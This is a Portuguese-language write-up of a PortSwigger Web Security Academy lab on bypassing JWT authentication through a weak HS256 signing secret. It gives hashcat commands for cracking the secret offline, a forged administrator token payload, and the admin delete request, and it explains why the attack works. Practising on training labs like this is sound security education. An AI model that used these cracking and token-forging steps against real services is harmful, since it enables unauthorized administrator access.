# Lab 03 — JWT Authentication Bypass via Weak Signing Secret

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-weak-signing-secret
**Categoria:** JWT

## Objetivo
Crackear o secret HS256 com hashcat, forjar um JWT com privilégios de administrador e deletar Carlos.

## Vulnerabilidade
A chave secreta usada no HMAC-SHA256 é fraca e está presente em wordlists públicas de secrets JWT conhecidos. Com o token JWT sendo transmitido ao cliente, qualquer pessoa pode tentar quebrar o secret offline sem interação com o servidor.

## Credenciais
- Conta própria: `wiener:peter`

## Passos para resolver
1. Fazer login com `wiener:peter` e capturar o JWT do cookie de sessão
2. Usar hashcat para crackear o secret com modo específico para JWT:
   ```bash
   hashcat -a 0 -m 16500 JWT_TOKEN_COMPLETO /usr/share/wordlists/rockyou.txt
   # Ou com wordlist especializada em secrets JWT:
   hashcat -a 0 -m 16500 JWT_TOKEN_COMPLETO jwt-secrets.txt
   ```
3. Identificar o secret descoberto (ex.: `secret1`)
4. Usar jwt.io ou JWT Editor para criar novo token assinado com o secret:
   - Header: `{"alg": "HS256"}`
   - Payload: `{"sub": "administrator"}`
   - Assinar com o secret descoberto
5. Usar o token forjado para acessar `/admin`
6. Deletar Carlos via `/admin/delete?username=carlos`

## Payload / Exploit
```bash
# Comando hashcat (modo 16500 = JWT HS256/HS384/HS512)
hashcat -a 0 -m 16500 eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ3aWVuZXIifQ.ASSINATURA jwt-secrets.txt

# Resultado esperado
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ3aWVuZXIifQ.ASSINATURA:secret1
```

```json
// JWT forjado — payload
{
  "sub": "administrator",
  "iat": 1234567890
}
// Assinado com: secret1 (ou o secret encontrado)
```

## Por que funciona
JWTs com HS256 são assinados com `HMAC-SHA256(base64(header) + "." + base64(payload), secret)`. Como o token completo é público (enviado ao cliente), o atacante pode testar cada palavra da wordlist como secret e verificar se a assinatura resultante coincide com a do token original — sem precisar contatar o servidor. O modo 16500 do hashcat implementa exatamente essa verificação. Uma vez com o secret em mãos, o atacante pode forjar tokens válidos com qualquer payload.
